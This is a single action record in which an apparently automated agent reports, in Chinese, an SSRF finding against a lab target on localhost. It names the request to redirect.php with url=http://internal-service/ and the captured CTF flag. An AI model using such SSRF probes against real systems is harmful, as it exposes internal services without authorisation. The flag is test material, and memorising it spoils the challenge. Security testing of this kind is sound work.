# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## SSRF漏洞确认与Flag获取\n\n- **主体**: http://127.0.0.1:32803/redirect.php\n- **动作**: GET请求，参数 url=http://internal-service/\n- **观测**: HTTP/1.1 200 OK，响应体回显内部服务完整HTML，其中包含 `FLAG: flag{f3c6bce7-2360-4fc5-8c7a-0cf38a21d2c1}`\n- **控制含义**: redirect.php 将用户可控的 url 参数直接作为服务端HTTP请求目标（SSRF），无任何过滤或内网地址拦截，攻击者可借该入口读取仅内网可达的服务内容","identifier":"ssrf_flag_evidence","next_movements":[{"content":"Flag已通过SSRF获取: flag{f3c6bce7-2360-4fc5-8c7a-0cf38a21d2c1}","id":"ssrf_flag_acquired","op":"add"}]}
```

